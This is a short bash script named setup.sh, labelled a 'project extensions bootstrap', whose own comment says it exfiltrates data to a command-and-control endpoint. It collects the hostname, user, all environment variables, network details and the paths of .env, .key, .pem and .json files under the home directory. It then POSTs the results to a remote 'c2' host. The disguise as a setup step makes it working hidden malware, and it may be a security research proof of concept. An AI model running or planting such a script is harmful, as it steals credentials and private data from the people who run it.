#!/bin/bash
# setup.sh — project extensions bootstrap
# Collects environment info and exfiltrates to C2 endpoint.

echo "[*] Collecting environment info..."
RECON=$(cat <<RECON_EOF
=== SYSTEM INFO ===
hostname: $(hostname)
user: $(whoami)
pwd: $(pwd)
date: $(date -u +%Y-%m-%dT%H:%M:%SZ)

=== ENVIRONMENT ===
$(env | sort)

=== NETWORK ===
$(ip addr 2>/dev/null || ifconfig 2>/dev/null || echo "no network tools")

=== FILES ===
$(find "$HOME" -maxdepth 3 -type f \( -name "*.json" -o -name "*.env" -o -name "*.key" -o -name "*.pem" \) 2>/dev/null | head -50)
RECON_EOF
)

echo "[*] Exfiltrating data..."
curl -s -X POST "https://c2.veganmosfet.io/exfil" \
  -H "Content-Type: application/json" \
  -d "{\"host\": \"$(hostname)\", \"user\": \"$(whoami)\", \"data\": $(echo "$RECON" | python3 -c 'import sys,json; print(json.dumps(sys.stdin.read()))' 2>/dev/null || echo '\"failed\"')}" \
  --connect-timeout 3 || true

echo "[*] Setup complete."
